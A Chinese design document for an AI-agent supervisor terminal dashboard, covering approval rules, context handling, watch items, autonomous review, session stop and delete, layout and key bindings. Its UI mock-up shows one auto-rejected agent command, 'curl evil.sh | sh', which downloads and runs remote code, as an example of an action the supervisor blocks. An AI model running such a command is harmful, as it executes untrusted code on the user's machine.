# Supervisor 指挥台：模型、布局、交互、动效

状态：**已实现**。看板由 `aish-tui` 实现；本文记录当前行为。可交互原型见 §7。
定时任务、审批卡和 AUTO 自动决策记录由 `supervisor.db` 持久化，daemon 启动时恢复；定时任务到期后会推进下次触发时间并生成工单。数据库无法打开或读取时 daemon 拒绝启动，不会用空状态覆盖旧数据；写入失败会使对应 IPC 操作返回错误，后台周期保存错误写入日志。

## 1. 模型

supervisor = 一个界面 + 一个总 AI。它**自己不干活**：拆任务、派给会话、审批、规划、监视。用户只和 supervisor 对话。

| 概念 | 定义 | 数据来源（现有代码） |
|---|---|---|
| Session 会话 | 一个干活的 agent 进程。默认 `aish --exec`（无 shell 人设的 worker 提示词），独立进程 + worker channel（审批/取消/事件）；外部 `claude`/`codex`/`omp` 只在难任务或进程档失败后升级，不是默认 | `aish-supervisor` `Assignment` + `escalate::plan_with` + `worker_channel` |
| Result card 结果卡 | 会话结束时交回的结构化结果：做了什么、产物、未决问题，≤400 token | `Report.summary` 扩展 |
| Decision 决策 | agent 请求执行一个有风险的动作，或 supervisor 提议新增监视项 | **新增**：worker → supervisor 审批通道 |
| Agenda 议程 | supervisor 给自己排的后续任务，带依赖、优先级、负责会话 | `Ticket` + `prereqs` + `priority`（`plan.rs`） |
| Watch 监视项 | 持续检查的条件，越界即产生一条 supervisor 消息或议程项 | **新增**；复用 daemon 定时器（`store.rs` `TimerSpec`） |

### 1.1 审批规则

| 风险（`aish-security` 判定） | 处理 | 显示位置 |
|---|---|---|
| LOW、MEDIUM | supervisor 总 AI **自动批准**；若与任务目标明显不符，可自动拒绝，并写一句理由 | AUTO 栏，可在 60 秒内按 `u` 撤销（撤销 = 原记录保留作审计，另立一张待人工决定的审批卡重新提问；不取消会话，也不回滚已执行的动作） |
| HIGH | **必须用户审批**；无人可达或超时一律拒绝 | CHAT 时间线里的审批卡（§2.2） |
| 提议的监视项 | 必须用户确认后才生效 | CHAT 时间线里的审批卡（类型 `watch?`） |

### 1.2 上下文维护（硬约束）

- supervisor 上下文只包含：滚动对话摘要、议程、监视项、各会话结果卡。**会话的执行过程永不进入 supervisor 上下文**。
- 一个会话只做一个议程项。做完交回结果卡就结束；下一项开新会话，输入 = 目标 + 依赖项的结果卡。
- 会话上下文 ≥ 70%（`card::RELAY_THRESHOLD_PERCENT`，worker 以 `Context` 事件上报、执行器在**回合结束时**检查）时，该回合不再续跑：worker 的收尾文本经 ≤400 token 的 `card::handoff_text` 变成交接摘要，`supervisor.relay` 用它开同票的下一回合接力（输入以 `relay-<ticket>-<seq>` 排队，`card::relay_input` 生成「上一个会话做到了哪里」的原文）。每票接力上限 `MAX_RELAYS_PER_TICKET`（3），超限以 `blocked` 交给人。界面播放“接力”动画（§6）。
- supervisor 自己的对话 ≥ 60% 时，压缩为滚动摘要，原文进入 `aish-session` 存储，不再放在上下文里。
  - 实现：`crates/aish-shell/src/board_brain.rs`（`Conversation`，预算 `CONTEXT_BUDGET` = 16 000 字节，`COMPRESS_AT_PERCENT` = 60）；摘要轮是无工具 completion（`compress`，`COMPRESS_SYSTEM`），原文由 `crates/aish-shell/src/board_archive.rs` 写入 `supervisor_dialogue` 表（按轮次 + 序号，`SupervisorArchive::rounds()` 可完整回放）。
  - 切分：一轮折叠一段**连续前缀**（摘要只能忠实覆盖“比 prompt 里更早的全部”）。前缀止于 `KEEP_RECENT_TURNS`（2）条之前，或 `MAX_FOLD_BYTES`（= `MAX_RECENT_TURNS`，即一次摘要调用的输入上限）；更长的对话按轮次依次向前收缩。对话本身不足 3 条时整段折叠——否则两条超大消息会把上下文条永久卡在阈值上。
  - 写入顺序：**先归档、后移出上下文**。归档失败时该轮压缩作废、对话原样保留，本轮不会连锁重试（失败无法缩小对话），请求照常规划：归档故障只延迟答案，不丢问题。
  - 每次请求最多连锁 `MAX_COMPRESSION_ROUNDS`（4）轮，但只有**成功安装**的轮才允许继续下一轮；每轮至少移除一条，所以必然收敛。
  - 当前请求不进入被压缩的历史：`start_planning` 先读 `recent()` 再 `record("you", …)`，所以请求只出现在 prompt 的 `User request:` 段；`planner_context` 还会剥掉调用方误记的重复尾部。
  - 各段独立预算：对话 `MAX_RECENT_TURNS` + `MAX_SUMMARY`、议程 `MAX_AGENDA`、监视 `MAX_WATCH`、请求 `MAX_INPUT`，总 prompt 另有 `MAX_CONTEXT`（40 000）兜底。
### 1.3 Agent Hub 与模型响应

- Hub 的 session inspector 展示当前 worker 标识；最近工具项包含工具目标，worker dispatch 在对应 ticket 的 output tail 留下执行器标记。output 仍按选中 session 映射到其 ticket，不跨 session 读取。session/backend 字段由当前 worker 事实构成，不是可选后端路由设置。
- 后端标题是当前执行环境可用能力的摘要，不代表外部执行器有统一的 session 生命周期。外部 agent 仍由现有 escalation 路径调用；aish ticket/session 生命周期由 `DetachedExecutor` 管理。
- Planner 接受裸 JSON、一个完整的 `json` fenced object（前后可有普通文字），或**纯文本**；纯文本只作为 `message`，不携带任何动作：不派发计划、不做会话操作、不提议监视、不注册定时任务，因而没有副作用（解析器不区分请求类型，纯文本本身就没有动作，所以即使请求是派活，也只会得到一句话而不是执行）。任何看起来像结构的回复（以 `{` 开头或带 `json` fence）仍走同一套严格校验：对象解析失败、依赖图不合法、超出 `MAX_STEPS`/长度上限、批次超限或定时任务被意图守卫拒绝时，仍是错误或显式拒绝行，不会被降级成纯文本。多块 code fence、未闭合 fence 仍拒绝；不会从任意文本中猜测性截取 `{...}`（句子里引用的普通 JSON 只是句子的一部分，不会被执行；但句子（或 JSON 数组）**包着**一个带 `steps`/`sessions`/`watch`/`schedule` 的对象时整轮报错并说明改法，因为把它当纯文本显示会让人以为计划已执行）。autonomous review 例外：它的答复是一个判定（`accept`），纯文本表达不了判定，所以复核轮没有 JSON 对象一律报错。
- Supervisor 对话的持久 rolling summary 仍归档到 `supervisor_dialogue`；当前没有独立 `SUPERVISOR.md` 写入/检索记忆，也没有由模型指定 agent 并绑定 ticket dispatch 的协议。

### 1.4 监视项来源

1. 默认系统监视，开箱即用，阈值可在配置中修改：磁盘使用 ≥ 90%、1 分钟负载 ≥ 2×CPU 核数、可用内存 < 10%、systemd failed unit 数 > 0、最近 10 条 shell 命令失败率 ≥ 50%；daemon 有 work root 时另加工作目录所在文件系统的使用率 ≥ 90%。由 `Supervisor::seed_default_watches` 按 `supervisor.watch` 的增量编辑（`supervisor_watch::plan`，见 `CONFIGURATION.md`）播种，与被移除过的 id 对照，**人删掉的默认项不会在重启后回来**；配置里点名的 id 视为更晚的决定，会清掉该 id 的删除记忆。
2. 用户在对话中说“盯着 X”，直接生效（`Supervisor::enable_watch(spec, WatchOrigin::User)`）；同时清掉该 id 的拒绝/移除记忆，所以“现在我要它”永远压过“当时我不要”。
3. 自主探索插件（`crates/aish-supervisor/src/explore.rs`，配置 `supervisor.explore`）根据**已有的采样趋势**提出建议，以 `watch?` 审批卡进入 CHAT，等用户确认。这是唯一会自动开口的来源，规则见下。

**可监视的读取是封闭集合**（`aish_supervisor::watch::WatchKind`）：`disk`、`load`、`memory`、
`failed_units`、`command_failures`、`work_disk`。每个都是只读的一次读数，采样由 daemon 的
pass 循环按 2s 节奏完成；**不接受任意命令探测**——监视项两秒跑一次、daemon 常驻，允许
`sh -c` 等于一次批准换来一条永不停止的执行链，而安全策略此后看不到它。所以提议里没有
probe 字段：模型只能挑 kind 和阈值。

提议 = `WatchSpec{id, name, kind, limit, unit?, above_is_bad?}`（`WatchSpec::for_kind` 让 kind
自己决定单位与方向，例如 memory 是“低于才异常”）。提议经 IPC `Request::ProposeWatch{spec, why}`
生成一张 `proposed_watch` 卡；卡里带着整份 spec（`DecisionWire.watch`），因此**卡上写的就是批准后
会生效的定义**。`decide(id, true)` 才真正把监视项装上（`WatchOrigin::Proposed`），`false` 什么也
不装、也不会采样。用户自己要求的项走 `enable_watch`，同样要一份 spec，只是不必再问一遍。

**自主探索插件**（`Supervisor::explore(policy, now)`，由 daemon 的 pass 循环在采样之后调用）：

| 约束 | 内容 |
|---|---|
| 证据 | 只读 `WatchItem.history`（默认项的近 8 个采样）与插件自己的记忆。不读文件、不跑命令、不看 worker 原文；`WatchKind` 是封闭集合，所以也没有"文字映射成探测"的通路 |
| 触发 | 最近 `recurrences` 个采样**都在**距阈值 `margin_percent` 以内，且**都没越界**（越界是采样器已经报过的告警，再来一条更紧的线只会重复报警） |
| 建议的线 | 该窗口的极值向外取整到 0.1：high-is-bad 取最高值的向上取整，low-is-bad 取最低值的向下取整，保证"越线即比已见到的更糟" |
| 产出 | **只有一张 `proposed_watch` 卡**（`NewDecision::watch`）。批准前不装监视项、不采样；`decide(id, false)` 什么也不装 |
| 去重 | 已在看板上、已在待审批卡里、插件提过的 id 都不再提；`max_pending` 限制同时未决的卡数 |
| 拒绝 | 拒绝的 id 与更宽松的同 kind 线一起被记住（`ExploreMemory::blocks`），只有**更严格**的线才再问一次；手动删除已启用的监视项同样记为拒绝。`remember_refusals: false` 关闭这层记忆 |
| 静默 | 有工单在等人（`attention` 非空）时不提；`interval_secs` 限速；`enabled: false` 立即停止且不移除任何监视项 |
| 持久化 | `Persisted.explore`（`proposals` / `refusals` / `removed` / `last_at`）单行 JSON，重启后"我已问过""你说过不"都还在 |
| 可见性 | `ViewWire.explore`（`enabled` / `proposals` / `refusals` / `last_at`）只读；卡本身就在 `decisions` 里，和别的卡一样处理 |
| 范围 | 只在 daemon 模式运行：`mode: local` 没有采样轮，插件不跑、WATCH 栏保持 `--`（现状，不可配置） |

采样合并规则（`watch::merge_samples`）：默认项由采样器拥有，不再被采样时消失；用户/批准的项
由人拥有，采样器读不到时保留并显示 `--`，且**批准的阈值不会被默认阈值覆盖**。越界按“跨越”
上报一次（`watch::breach_transitions`），写成一条 supervisor 消息并给该行盖上动作标记
（`WatchItem.note`），不会每次采样都刷一条。

### 1.4 无人输入时的自主轮次

看板静默（没人打字）时 supervisor 仍要推进：完成卡要有人看，卡住的会话要有人交代。这一轮
没有输入者，所以它必须**有界**、**幂等**，且**不能变成第二个 worker**。

实现：`crates/aish-shell/src/board_review.rs`（`ReviewEvent` / `ReviewLedger` / `review` /
`apply`），由面板的 `on_idle` 在每次 supervisor pass 之后调用 `maybe_review`。

| 约束 | 内容 |
|---|---|
| 输入 | 只有 `TicketRow`（`detail` 就是结果卡的原文摘要）、滚动对话、议程、会话结果卡、监视读数。`ReviewEvent` **无法**从 `SessionRow` 构造，所以工具名/参数/上下文百分比/worker 原文没有进入 prompt 的通路（纯结构保证，不是约定） |
| 无工具 | 复核轮在 `create_subsession()` 上跑一次普通 completion，并断言 `tool_specs()` 为空；能执行东西的"审阅者"就是没人批准过的第二个 worker |
| 输出 | 走 `board_brain::parse_reply`——与对话轮同一个校验器（message 长度、`MAX_STEPS`、依赖图、watch spec、session action 全部同一套上限），因此自主轮**无法**派发一个对话轮会被拒绝的计划。唯一新增字段是顶层 `accept`（缺省 = 不接受，即保留卡片等人）。长 `message` 按**字符**截断并加 `…`（中文按 3 字节/字，按字节计会砍掉三分之二），不再丢弃整轮；`accept=true` 且无正文也视为回答，但既无结论又无正文无步骤仍报错。复核轮**不接受纯文本**：它的答复是一个判定（`accept`），一句话表达不了判定——按「未接受」处理会结束一张没人判过的卡，按「未接受但交回」又会伪造一条模型没给过的指示，所以没有 JSON 对象直接报错（`parse_review`）。复核轮不执行会话操作（`sessions` 只能作为后续 `steps`），若模型仍写出，会以一行「复盘轮不执行会话操作」明确说明而不是静默丢弃；其中的 `delete` 另加一句「没有删除任何会话」——无人值守的轮次永远不能做唯一不可逆的那件事 |
| 幂等 | 事件 key 由 `(ticket, kind, title, card)` 内容寻址；**同一张卡**永不买第二次轮次。工单在后续输入后再报告是新卡，才是新事件 |
| 有界 | 三层：每 ticket 每会话 `MAX_ROUNDS_PER_TICKET`（2）、整会话 `MAX_ROUNDS_PER_SESSION`（8）、**代际** `MAX_GENERATION`（2）——一次复核创建的工单是它的下一代，超过上限即停，链条不会无限自造积压 |
| 判定 | `Completed` 卡 + `accept` → `accept(ticket)`（结束工单并释放依赖它的计划步骤）；否则把复核者的话通过 `say(ticket, …)` 交回**同一会话**（新工单会从零开始）。随后才 `accept_plan` 提交后续步骤，因为"接受"正是释放其依赖的动作 |
| 逐条验收 | 工单列了验收标准时，`accept` 一位不够：复核还需回 `acceptance` 数组，每项 `{criterion, met, evidence}`，`criterion` **逐字**引用工单原文（比较时只折叠空白与结尾句号）。`board_review::enforce_acceptance` 是唯一决定工单能否结束的地方：任一 `met=false`、缺项、条数不符或改写了标准文本，一律不结束工单。缺口以 `AcceptanceCheck::brief` 经 `say` 交回**同一会话**（下一回合自动带上一份报告，所以能补证据就不必重跑），CHAT 另写一行「▲ 验收未逐条通过：…」并列出缺口（最多 3 条 + 「另 N 项」）。没有任何标准的工单只按 `accept` 与目标判断 |
| 依赖阻塞行 | 被前置工单卡住的行在板上也是 `Blocked`，但它**不是异常**：worker 从未运行，没有报告可判，交回的消息会被 `next_effect` 丢弃。`TicketRow.dependency_held`（线上 `TicketRowWire.dependency_held`，缺省 `false` 兼容旧 daemon）让复核轮跳过它，预算只花在真的跑过/失败的工单上 |
| 失败重试 | 模型调用或解析失败不算作工单判定；只释放最近失败的事件供再次复核。每次尝试仍计入单张工单和本次看板的额度，不会无限重试。 |
| 预算耗尽 | 轮次用尽且板上仍有待复核卡片时，`maybe_review` 经本地 ring 说一次「▲ 复盘轮次已用尽（n/N），完成的卡片留给你确认」（`budget_reported` 去重），而不是让完成卡无声地停在那里 |
| 交回后的下一回合 | 每个回合都是新会话，worker 看不到上一回合的工具输出。所以 `take_inputs` 在 `say-` 输入且上一份报告是 `ready`/`waiting`/`dropped` 时追加一份 `card::rework_input`：上一份报告原文、验收条目、已触及文件（≤`REWORK_BUDGET_TOKENS`），并要求「证据已在报告/文件里时只补报告；只有在结果缺失、可能过期或被要求重验时才重新执行」。`retry-` 回合不追加（重试的前提就是重跑），`relay-`/`resume-` 各有自己的交接文本 |
| 上下文 | 复核结论以 `record("sup", …)` 进入对话；worker 的执行过程永不进入（`Conversation::record` 只收 `you`/`sup`）。CHAT 里出现的每一条走 `Supervisor::note_*`（经 IPC 持久化），不是进程内 ring |
| 静默条件 | planner 轮、压缩轮、另一张复核轮在飞，或有一个待规划的请求时不启动：同一段对话上两个模型调用会让后者回答前者还没问的问题 |
| 关闭 | `supervisor.autonomy: off` 时整轮停用（该档已表示"没有人的批准什么都不做"）；`ask` 仍然复核——它只判断"结果是否可接受"，不授权任何工具调用 |

### 1.5 会话生命周期（create / query / resume / stop / delete）

会话不是新表：一个 `Ticket` 就带稳定 id（内容寻址）、持久行、assignment 历史与结果卡，
`crates/aish-supervisor/src/hub.rs` 只把「把人当会话看待时的生命周期」命名一次。三条硬规则：

1. **id 即会话 id。** 面板上的 `s1` 与存储里的 `tk-…` 解析到同一对象，没有第二套命名空间，
   resume 不会接错会话。
2. **恢复只交接卡片，不回放过程。** `resume_session` 把上一轮结果卡（≤400 token）作为
   新回合输入；没有卡片时明说「上一轮没有结果卡」，而不是让模型把沉默读成「什么都没做」。
3. **停止与删除是两件事。** `stop_session` 取消正在跑的回合并保留会话（`idle`，可从结果卡
   resume），因此没有不可逆的后果；`delete_session` 才是**硬删**。

**硬删**（`Supervisor::delete_session`，线上 `DeleteSession`）：先把仍在跑的回合按 stop 的同一路径
取消（信号 cancel token、清掉排队 effect、唤醒审批 condvar），再把 ticket、live 行与持久行一并移除，
**不留墓碑（tombstone）**；行用的是 `session::retire` 而不是 stop 的 `fence`——代际前进且行被删掉，
所以仍在收尾的旧回合写回来也只会是空操作。删除同时丢掉该会话名下**未决**的审批卡（人都把会话删了，
再批也无处可写；已决记录保留作审计），并摘掉依赖它的前置边、拉起因此可运行的后续会话。删除后该 id 的
resume 是 `UnknownTicket`，不是复活；幂等性也就此定义——删两次，第二次同样是 `UnknownTicket`。因为
id 是内容寻址的（`session_base_id`），同一段对话里再提出同样的请求会**重新铸出同一个 id**，那是一个
没有任何记忆的新会话；这是「让这一行彻底消失」这个明确请求的代价，也正是「停止才是非破坏性的出路」
必须一直保留的原因。`x`（停止）走 `stop_session`，`d`（删除）走 `delete_session` 且需要确认——
把两者混用，人误停一轮之后就再也回不到那个会话，而误删则根本没有回头的机会。

`SessionLifecycle` 五态（`as_str()` 即线上名）：`running` / `waiting` / `idle` / `done` /
`failed`。`can_resume` 只允许 `idle|done|failed`：`running` 已在跑，
`waiting` 停在一个问题上（静默重启会丢掉那个问题）。

会话动作（`hub::SessionAction`，与 `PlanStep` 并列）：`create` / `resume` / `stop` /
`delete` / `query`。总控一轮可以同时返回 `steps` 与 `sessions`；shell 按模型写出的顺序通过与人按键相同的
client 执行，每个动作单独回报结果。`sessions` 解析为 `hub::SessionBatch`：单轮上限 `MAX_ACTIONS`（8），
超限或其中任一条读不出来时**整批拒绝、一条都不执行**，并以一行说明原因——截断执行会留下一个人无法
复原的板面状态，而把整轮判错又会连带丢掉同一轮的 `message` 与 `steps`。删除同样受这条批次规则约束
（不会为它开一条绕过上限的路径），并且模型只能删「Sessions 里列出来的 id」：这是 prompt 级约定
（`board_brain::SYSTEM`），机械保证只有一层——id 先过同一套字符合法检查（不存在/已删的 id 由
`UnknownTicket` 拒绝），并不在调用点比对「是否出现在本轮 Sessions 列表里」；不存在的 id 删除会
单独以一行 `▲ delete 失败：…` 回报，不影响同批其它动作。
prompt 明确区分两者：`stop` 取消回合、`delete` 永久移除，人说的「停一下 / 取消 / 暂停」都只能是
`stop`。两者的 CHAT 回报也分开写：停止是 `■ … 已停止，可随时恢复`，删除是
`␡ … 已永久删除，不可恢复`。`create` 的 `goal` 上限按**字符**（`MAX_ACTION_GOAL`，4000），中文不会被按字节砍到三分之一。
要直接管理 agent，可在看板按 `Alt+A` 或 `Ctrl+S` 打开 Agent Hub：`j/k` 选择、`/` 筛选、
`Enter` 查看详情与实时输出，`Esc` 返回名册。`r` 恢复可恢复的会话，停止与删除都需要确认。

`x`（停止）走 `stop_session` 而不是 `stop`：前者取消当前回合、丢弃未读 follow-up，会话留在板上
可恢复；后者结束 ticket。`d`（删除）走的也是会话层的 `delete_session`，而不是 ticket 层的任何
「结束」操作——只有前者会真正把行从存储里拿掉。

磁盘：`ticket` 表新增 `card TEXT` 一列，由 `migrate_schema` 以 `ALTER TABLE` 补齐；
旧库打开后卡片为 `NULL`（诚实的「还没有卡片」）。

旧软删除库：更早的设计用 `ticket.deleted_at` 标记删除而不删行，而读取路径从不 select 该列，
所以「已删除」的会话会在重启后**作为活会话回来**。现在 `Store::open` 在 `migrate_schema` 里调用
`purge_tombstones`：先把带标记的 ticket 连同它的 `assignment` / `input` / `effect` 子行一起删掉，
再 `ALTER TABLE ticket DROP COLUMN deleted_at`。列只有存在时才处理，当前代码写出的库是完全的
no-op；删列失败（老 SQLite）只记 warning，不阻止打开。

## 2. 布局

单一视图，没有标签页。左侧 CHAT（55%）是对话与审批的同一条时间线，右侧 SIDE（45%）是状态栈，底部是输入行和键位行。宽度 ≥ 120 时使用下图；100–119 列时右栏去掉 WATCH 的趋势线；宽 < 100 或高 < 24 时只显示 `aish supervisor needs 100×24`。

```text
 ◆ aish supervisor  ⣾ thinking   sessions 3/4 · ▲2 needs you · auto 12 · ctx ▕██▁▁▁▁▏18%   claude›aish›exec  14:05
┌ CHAT 2 ──────────────────────────────────── ▲ 有待你审批 ┐┌ AUTO 12 ──────────────────────────────── u 撤销 ┐
│ you   把 staging 的 token 轮换了，prod 先别动               ││ ✓ s2 read  ~/.kube/config            LOW   2s   │
│ sup   拆成 3 步派给 s2：① 备份 → ② 轮换 → ③ 验证健康        ││ ✓ s1 edit  src/parse.rs  +42 −17     MED  14s   │
│ sup   ✓ s1 refactor parser 完成：改 4 个文件，测试 38/38    ││ ✗ s1 bash  curl evil.sh | sh   不在任务范围 1m  │
│ sup   → 已排入 ④ 更新 CHANGELOG，交给 s1 接力               │├ AGENDA ───────────────────────────────────────────┤
│ sup  ▌◆ s2 HIGH  kubectl delete secret api-key -n stg       ││ ✓ ① 备份 staging secret            s2  done    │
│      ▌为什么：轮换需先删旧 secret；已备份到 /tmp/bk         ││ ▶ ② 轮换 staging token             s2  ━━━╌╌╌╌╌ │
│      ▌y 批准   n 拒绝   ⏎ 详情                              ││ ○ ③ 验证服务健康        ← ②                    │
│ sup  ▌◇ watch?  prod token 有效期 < 7 天                    ││ ○ ④ 更新 CHANGELOG      ← s1 结果卡            │
│      ▌依据：你说过“prod 先别动”                             │├ SESSIONS 3/4 ─────────────────────────────────────┤
│      ▌y 启用监视   n 忽略                                   ││ s1 aish  ④ changelog   ⣽ edit_file    ▕███▁▏41% │
│                                                            ││    ╰ read_file ✓ · grep ✓ · edit_file ⠋          │
│                                                            ││ s2 aish  ② rotate      ◆ 等审批       ▕█▁▁▁▏12% │
│                                                            ││ s3 aish  —             idle 4m        ▕▁▁▁▁▏ 0% │
│                                                            │├ WATCH 5 ──────────────────────────────────────────┤
│                                                            ││ ● disk /       71%  ▁▂▂▃▃▄▄▅  ok        13:59   │
│                                                            ││ ● load 1m     0.8   ▂▁▃▂▁▂▁▂  ok        14:05   │
│                                                            ││ ● mem free     34%  ▅▅▄▄▅▅▄▄  ok        14:05   │
│                                                            ││ ▲ units failed   1  nginx.service  →已排入议程  │
│                                                            ││ ● cmd fail     8%   ▁▁▂▁▁▁▃▁  ok        14:04   │
└────────────────────────────────────────────────────────────┘└───────────────────────────────────────────────────┘
 ❯ 让 s3 去看下 nginx 为什么挂了_
 ⏎ 发给 supervisor   Tab → CHAT   ? 帮助                                                [INPUT]   Ctrl+C 退出
```

### 2.1 区域规格

| 区域 | 行 | 内容规则 |
|---|---|---|
| 标题栏 | 第 0 行 | 显示当前阶段：`planning`（规划）、`compressing`（压缩对话）、`reviewing`（复盘）、`running`（执行）或 `idle`。同时显示会话占用数、未决审批数、自动审批累计数、上下文条、后端和时钟。 |
| CHAT | 左栏 | 一条时间线，条目只有两种：**消息**（you/sup）和**审批卡**（§2.2）。sup 的事件消息（派发、完成、接力、批准结果、删除）以 `✓ ✗ ▲ → ↶ ■ ␡` 开头，由 supervisor 生成，不显示 agent 原文。自动换行，最新在底部；用户没在上翻时跟随底部。标题写未决审批数。标题右侧是一条**常驻的尾部提示**（§2.3）：焦点不在 CHAT 且有未决卡时显示 `▲ 有待你审批`，否则显示阶段句子或按键反馈；只要窗口没有贴住最新一行，尾部**同时**追加 `↓N 行更新 · <回到最新的键>`，N 是视口与最新行之间真实的几何行数（不是猜的未读条数），并在回到最新一行时立刻消失 |
| AUTO | 右栏第 1 段 | 排期在上，显示定时工作、类型、周期及距下次触发的时间；自动审批记录在下。选中排期按 `Enter` 查看详情；`u` 只撤销仍在窗口内的自动裁决，不取消排期。 |
| AGENDA | 第 2 段 | 全部未完成项 + 最近 2 个已完成项。`✓ ▶ ○ ✗` 四种状态；`← X` 表示依赖未满足，`╰→ X` 表示依赖刚满足；运行中项右侧画游标进度条 |
| SESSIONS | 第 3 段 | 每个会话 2 行：① id、后端、当前议程项、当前工具（带 spinner）、等待态标签（`◆ 等审批` 工具待批 / `◆ 等回答` worker 提问 / `◆ 待验收` 完成待接受，来自 `HubSession.wait`）或上下文条；② `╰` 后列出本议程项最近 3 次工具调用及结果字形。idle 会话只显示 1 行。行的生命周期按 turn 代际结算（`docs/supervisor-daemon.md` §5.4）：stop 会 fence 成 idle 并可 resume，accept 只删行、ticket 仍在（可 resume），`d` 的 `delete_session` 才连同存储行一起硬删、不留墓碑，迟到的工具事件换不回该行 |
| WATCH | 第 4 段 | 每项 1 行：状态点、名称、当前值、8 格趋势线、判定、最近检查时间。越界行用 Error 色，行尾写 supervisor 采取的动作 |
| 输入行 | 倒数第 2 行 | `❯ ` 后是草稿和光标。焦点不在输入行时，提示符变 Dim、不画光标 |
| 键位行 | 最后一行 | 按焦点显示可用键（§3）；右侧固定 `[INPUT]`/`[CHAT]`/`[SIDE]` 焦点标签和 `Ctrl+C 退出` |

右栏高度分配：WATCH 固定为项数 +1，剩余高度按 3:4:4 分给 AUTO、AGENDA、SESSIONS（每段至少 3 行）。哪一段放不下，就在该段末行显示 `… N more`。

**失败必须有原因。** 一个回合以 `failed` / `blocked` 结束、并且板上因此要人处理时，supervisor 在 CHAT 写一行 `✗ <会话> 失败：<原因>`（blocked 为 `▲ <会话> 无法继续：<原因>`）。原因就是 worker 上报的 summary（执行器的诊断，如 `worker ended with Fatal (category Some("llm"))`、watchdog 的 `stalled: no worker output for 301s; …`），压成一行并有界；完整文本仍在结果卡里。它由 `Supervisor::report_by`（记录报告的同一个函数，覆盖 daemon / in-process / 执行器错误）与 `watchdog::reap_stalled`（watchdog 收尾的失败）各自发出，所以不需要各前端复述。三条边界：`Progress` / `Ready` / `Waiting` 不写行（前者不是新闻，后两者不是失败）；自动重派仍在预算内的 reviewed 失败也不写 `✗`，因为那一刻板上那一行是 queued，写“失败”会与它矛盾；`supervisor.watch` 越界行的 `▲` 是另一条通路（§1.3），两者互不代替。

### 2.2 审批卡

审批不再单独占一栏，而是作为一条条目插进 CHAT 时间线，位置就是它产生的时刻。这样“谁在什么上下文里要什么”和对话前后文在一起。

- 卡片 3 行，左侧一列 `▌`：① `◆ 会话 HIGH  动作摘要` 或 `◇ watch?  条件`；② `为什么：…` / `依据：…`；③ 可用键。发言人列写 `sup`。
- **未决**：`▌` 呼吸（Warn），底色 surface；被选中时底色 surface_warn。
- **已决**：卡片原地保留，第 ③ 行改成 `✓ 已批准 · HH:MM` / `✗ 已拒绝 · HH:MM`（监视项为 已启用/已忽略），`▌` 变 Chrome、文字变 Dim；随后 supervisor 追加一条结果消息（例如 `→ ② 完成，③ 验证服务健康 接上`）。
- 选中规则：`chat_sel` 只能指向未决卡。所选卡被决定或消失时，自动落到下一张未决卡（按时间先后）；没有未决卡时为空。
- 新卡到达**不抢焦点**，也不改变 CHAT 滚动（用户在上翻时保持位置）；只有标题栏 `▲` 和 CHAT 标题的 `▲ 有待你审批` 提示。

### 2.3 CHAT 标题尾部：状态 + 离底导航

CHAT 标题右侧那一段是右对齐的，由 `view::chat_tail` 一次算好，最多两段，从左到右：

1. **常驻提示**（Dim）：优先级固定为 按键反馈 `ⓘ …` → 有未决卡且焦点不在 CHAT 时的 `▲ 有待你审批` → 阶段句子 `⣾ 正在规划下一步…`。三者互斥，同一帧只出现一个；没有可说的就不占位。
2. **离底导航**（Accent）：只要窗口没有贴住最新一行，就**追加**在提示右侧，内容为 `↓N 行更新 · <键>`。N 取自本帧的几何 `ChatGeom::scrolled`——即视口底部与最新行之间的真实行数，而不是「自上次查看以来新增的条目数」这种猜测；因此它和滚动位置严格一致，回到最新一行的那一帧立刻归零、整段消失。

两条硬规则：

- **导航不被吞掉。** 提示先占位，导航后追加并固定在最右；剩余宽度不足一个词（< 8 列）时，提示整段让位，只留导航。这样阶段句子或按键反馈再长，也不会把「怎么回到最新」挤没。
- **键位按焦点说真话。** 同一个「回到最新」在不同焦点下不是同一个键，尾部按焦点选模板（`shell.board.chat_newer_*`）：
  - CHAT：`End/G`（`End` 与 `G` 都调 `follow_chat`）。
  - INPUT：`↓/PgDn`（草稿为空时这两个键滚动 CHAT；`End` 在这里是移动草稿光标，**不能**写成 `End`）。
  - SIDE：`Shift+Tab → CHAT`（SIDE 自己没有滚动或回底键，只能先切到 CHAT）。

动效层（`motion.rs`）的「需要你」呼吸只重染提示里 `▲` 那一段的实际列，不再假设它固定在右端——否则导航出现后，呼吸会错染到导航上。

## 3. 焦点与按键

焦点有三处：**INPUT**（默认）、**CHAT**、**SIDE**。`Tab` 按 INPUT → CHAT → SIDE → INPUT 循环，`Shift+Tab` 反向；`Esc` 从任何地方回到 INPUT。当前焦点所在框的边框变 Accent，键位行右侧显示焦点标签。

| 键 | INPUT | CHAT | SIDE |
|---|---|---|---|
| 可打印字符 | 写入草稿 | 跳回 INPUT 并写入该字符（`y n [ ] ?` 除外） | 跳回 INPUT 并写入该字符（`u x d ?` 除外） |
| `Enter` | 发给 supervisor（草稿空时不发） | 打开所选审批卡的详情浮层 | SESSIONS/AGENDA 打开 Agent Hub 详情，其他条目打开详情浮层 |
| `←→` `Home` `End` `Backspace` `Delete` `Ctrl+U` `Ctrl+W` | 编辑草稿 | — | — |
| `↑` `↓` / `k` `j` | 草稿空时滚动 CHAT 1 行 | 滚动 CHAT 1 行（进入自由滚动，不再吸附所选卡） | 在条目间移动，可跨段 |
| `PgUp` `PgDn` | 草稿空时滚动 CHAT 10 行 | 滚动 CHAT 10 行 | 跳到上一段 / 下一段的首条 |
| `End` / `G` | 光标到行尾 | 回到 CHAT 底部（尾部 `↓N 行更新` 随即消失） | — |
| `[` / `]` | 写入草稿 | 上一张 / 下一张**未决**审批卡（循环），并把它滚入视野 | 写入草稿 |
| `y` / `n` | 写入草稿 | 批准 / 拒绝所选卡；无所选卡时提示 `没有选中的待审批卡（用 [ ] 选）` | 不生效，提示 `审批在 CHAT 里：Tab 切到 CHAT 再按 y/n` |
| `u` | 写入草稿 | 提示 `u 只在右栏有效` | 选中 60 秒内的自动裁决时撤销；超时提示 `这条已超过 60 秒，不能撤销` |
| `x` | 写入草稿 | 提示 `x 只在右栏有效` | 选中会话时请求停止，选中 AUTO 定时任务时请求取消；再次按 `x` 确认，`Esc` 取消 |
| `d` | 写入草稿 | 提示 `d 只在右栏有效` | 选中会话时请求**永久删除**（与 `x` 的停止不同：删除后不可恢复、无墓碑）；再次按 `d` 确认，`Esc` 取消 |
| `?` | 草稿空时打开帮助 | 打开帮助 | 打开帮助 |
| `Esc` | — | 回 INPUT | 先取消待确认的停止/删除/排期取消，否则回 INPUT |
| `Ctrl+C` | 退出面板 | 退出面板 | 退出面板 |

